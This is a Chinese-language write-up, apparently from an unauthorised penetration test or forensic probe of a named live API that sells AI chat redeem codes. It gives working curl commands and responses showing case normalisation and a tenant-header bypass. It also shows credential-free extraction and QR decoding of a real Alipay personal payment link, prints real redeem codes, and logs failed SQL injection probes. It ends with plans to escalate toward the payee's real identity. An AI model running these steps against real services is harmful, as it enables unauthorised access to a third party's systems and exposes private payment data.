# 兑换码反查 → 真实收款码提取（资金链路取证）

## 1. 码大小写归一化（熵下降）
```bash
curl -sS -k --noproxy '*' -X POST "https://api.ailighthousehub.com/api/redeem/verify" \
  -H 'Content-Type: application/json' -d '{"code":"light-az47-rg6f"}'
# → 200 / 1310B，与全大写码命中同一 orderNo
```
服务端对 code 做 upper 归一化 ⇒ 码空间等效缩小为全大写形式；同时再次证明入参只做规范化、不做归属校验。

## 2. 跨品牌/租户头不参与授权
同一码加上 `X-Site-Host: chatgpt360.pro`（原单 source=claude360.pro-web/LIST-000061）→ 仍 200 返回同一 orderNo。

## 3. 真实支付宝个人收款码提取（核心）
```bash
# 3.1 用一枚真实码拿订单对象
curl -sS -k --noproxy '*' -X POST "https://api.ailighthousehub.com/api/redeem/verify" \
  -H 'Content-Type: application/json' -d '{"code":" LIGHT-AZVW-FFAB"}' -o order.json
#   → 200 / 2012B：paymentProvider=personal_code, paymentChannel=alipay_personal,
#     paymentOptions[0].codeImage = https://api.<API>/api/content/pay-qr?channel=alipay_personal&v=<64hex>

# 3.2 零凭据拉图（v hash 必带，缺则 404/0B）
curl -sS -k --noproxy '*' "<codeImage URL>" -o qr.jpg
#   → 200 / 45303B / image/jpeg / 416x415

# 3.3 解码出真实收款链接
python3 -c "import cv2;d=cv2.QRCodeDetector();print(d.detectAndDecode(cv2.imread('qr.jpg'))[0])"
#   → https://qr.alipay.com/tsx11783ztd29ichyquni97
```
注意：同一 codeImage URL 在**前端品牌域**（claude360.pro）返回 404，只在 api 域可达；`v` 参数是必需校验，不可省略也无法用通道名单独枚举（8 个通道名无 v 全 404/0B）。

## 4. 阴性（别在这上面耗时间）
| 试探 | 结果 |
|---|---|
| `' OR 1=1--` / `LIGHT-AZ47-RG6F'--` / `AND SLEEP(0)` | 全 404/95B `REDEEM_CODE_NOT_FOUND`，无延迟无报错 ⇒ 参数化 |
| `%` / `LIGHT-%` / `LIGHT-AZ47-RG6F%` | 全 404 ⇒ 无可枚举的 LIKE 通配 |
| `LIGHT-AZ47` / `LIGHT-AZ47-RG6` / `LIGHTAZ47RG6F` | 全 404 ⇒ 仅精确整码 |
| 用 redeemCode 当 `X-Order-Lookup-Token` / `?token=` 打 `GET /api/orders/{orderNo}` | 401/145B `ORDER_TOKEN_REQUIRED`（paid-claim 同） ⇒ 码不能直升订单写面 |
| `POST /api/orders/query` 的 `{}` / `{orderNo}` / `{email}` | 全 400/87B `INVALID_INPUT`，契约未还原 |

## 5. 判据与定级
- 判据：`data.order.paymentOptions[].codeImage` 非空 → 拉图 200 且 content-type 为图片 → 解码得到 `https://qr.alipay.com/*` 或 `wxp://`。
- 危害：持码人可无凭据提取**该单实际收款账户**的收款链接，属资金链路里「通道/收款方」这一环的实物级证据；仍属 medium（不含交付物、不含完整身份），但比单纯字段泄露更接近资金侧。
- 升级条件：由该收款链接/收款方进一步关联到平台主体实名，或证明码可枚举。